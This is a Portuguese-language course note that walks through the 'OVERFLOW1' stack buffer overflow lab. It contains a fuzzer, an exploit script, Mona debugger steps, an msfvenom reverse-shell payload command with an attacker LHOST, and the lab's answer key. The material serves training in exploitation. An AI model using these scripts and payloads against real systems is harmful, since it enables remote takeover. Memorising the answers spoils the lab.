---
tipo: curso
notion_id: 1c3b843c69aa81a1b11dc0be5bae2de2
fonte_url: https://app.notion.com/p/1c3b843c69aa81a1b11dc0be5bae2de2
titulo_original: Overflow 1
caminho_original:
- GDS Defence
- Cursos
- Buffer Overflow
- Métodos de Buffer Overflow
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:39:22.963Z'
tags:
- area/seguranca-de-aplicacoes-e-produtos
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-de-memoria
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Buffer Overflow/Métodos de Buffer Overflow/Overflow 1 1c3b843c69aa81a1b11dc0be5bae2de2.md
cobertura_conteudo: completa
responsavel: gds_area_08
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Buffer Overflow
modulo: Aulas e materiais
---
# Overflow 1

[[08 - Segurança de aplicações e produtos/Cursos/Buffer Overflow/00 - Curso - Buffer Overflow#Aulas e materiais|Buffer Overflow]]

# OVERFLOW1

[[99 - Anexos/GDS Defence/attachments/6ef4f79a-9ef5-4fa7-86d5-9106ed9ff801/exploit.py|exploit.py]]

[[99 - Anexos/GDS Defence/attachments/6518de03-668c-481b-856a-c2be433fa41c/fuzzer.py|fuzzer.py]]

Execute o **Immunity Debugger** como Administrador. Em seguida, navegue para `File` -> `Open` -> `oscp.exe`. Para executar o binário, selecione `Debug -> Run`.

Podemos nos conectar ao serviço via netcat:

```yaml
nc 10.10.28.219 1337
```

## Configuração do Mona

Defina uma pasta de trabalho **(importante fazer isso sempre que abrir o Immunity Debugger)**:

```arduino
!mona config -set workingfolder C:\mona\%p
```

## Fuzzing

Crie este script na máquina de ataque:

```
# cat fuzzer.py
```

```python
#!/usr/bin/env python3

import socket, time, sys

ip = "10.10.28.219"

port = 1337
timeout = 5
prefix = "OVERFLOW1 "

string = prefix + "A" * 100

while True:
  try:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
      s.settimeout(timeout)
      s.connect((ip, port))
      s.recv(1024)
      print("Fuzzing with {} bytes".format(len(string) - len(prefix)))
      s.send(bytes(string, "latin-1"))
      s.recv(1024)
  except:
    print("Fuzzing crashed at {} bytes".format(len(string) - len(prefix)))
    sys.exit(0)
  string += 100 * "A"
  time.sleep(1)
```

## Replicação do Crash & Controle do EIP

```
# cat exploit.py
```

```python
import socket

ip = "10.10.28.219"
port = 1337

prefix = "OVERFLOW1 "
offset = 0
overflow = "A" * offset
retn = ""
padding = ""
payload = ""
postfix = ""

buffer = prefix + overflow + retn + padding + payload + postfix

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

try:
  s.connect((ip, port))
  print("Sending evil buffer...")
  s.send(bytes(buffer + "\r\n", "latin-1"))
  print("Done!")
except:
  print("Could not connect.")

```

Use `cyclic` para criar um padrão cíclico 400 bytes maior que o número de bytes que causaram o crash do servidor:

```ruby
user@arch:~$ cyclic <length>
```

O `oscp.exe` deve crashar, então use este comando no Immunity Debugger para encontrar o padrão cíclico:

```diff
!mona findmsp -distance <length>
```

Veremos uma linha contendo:

```sql
EIP contains normal pattern : ... (offset XXXX)
```

O valor `XXXX` é o deslocamento de bytes necessário para alcançar o registrador EIP. Depois disso, podemos adicionar quatro bytes ao endereço de retorno. Modifique `exploit.py` para usar esse deslocamento, use um payload vazio por enquanto e defina a variável `retn` como `BBBB`.

Depois de executar o exploit novamente, devemos ver o EIP sobrescrito com 4 B's.

## Encontrando Caracteres Inválidos

Gere um bytearray no Mona (excluindo `\x00`):

```python
!mona bytearray -b "\x00"
```

Gere uma string de caracteres inválidos idêntica ao bytearray:

```python
for x in range(1, 256):
	print("\\x" + "{:02x}".format(x), end='')
print()
```

Defina o `payload` em `exploit.py` para a string de caracteres inválidos e execute o exploit novamente.

Encontre o endereço que o registrador ESP está apontando e substitua no seguinte comando:

```python
!mona compare -f C:\mona\oscp\bytearray.bin -a <address>
```

Uma janela será exibida mostrando a comparação do `bytearray.bin` com os bytes na memória. Nem todos serão caracteres inválidos, já que alguns caracteres podem corromper o próximo byte ou a string inteira.

Atualize o script `exploit.py` para remover caracteres inválidos e gere um novo bytearray no Mona especificando os novos caracteres inválidos. Repita o processo até que o resultado da comparação seja "Unmodified".

## Encontrando um Ponto de Salto

Execute o seguinte comando e especifique todos os caracteres inválidos na opção `-cpb`:

```arduino
!mona jmp -r esp -cpb "\x00"
```

Isso encontrará todas as instruções `jmp esp` cujo endereço não contém caracteres inválidos (o registrador ESP apontará para instruções após a instrução `ret`).

Atualize o script `exploit.py` e defina a variável `retn` para um desses endereços (usando little endian).

## Gerar Payload

Execute o seguinte comando `msfvenom` e especifique os caracteres inválidos com `-b`:

```css
msfvenom -p windows/shell_reverse_tcp LHOST=10.6.23.1 LPORT=4444 EXITFUNC=thread -b <badchars> -f c
```

Copie esses bytes para a variável `payload` no script `exploit.py`.

## Preencher com NOPs

Como o payload provavelmente usou um encoder, precisamos de espaço na memória para ele ser descompactado. Podemos fazer isso adicionando 16 ou mais bytes "no operation" (`\x90`) na variável `padding` em `exploit.py`:

```python
padding = "\x90" * 16
```

## Exploração

Inicie o listener netcat na máquina de ataque e execute `exploit.py` contra o servidor vulnerável. Se o prefixo, deslocamento, endereço de retorno, preenchimento e payload estiverem configurados corretamente, agora devemos ter uma shell reversa.

## Perguntas

Qual é o deslocamento do EIP para OVERFLOW1?

```yaml
1978
```

Na ordem de bytes (ex.: \x00\x01\x02) e incluindo o byte nulo \x00, quais eram os caracteres inválidos para OVERFLOW1?

```
\x00\x07\x2e\xa0
```
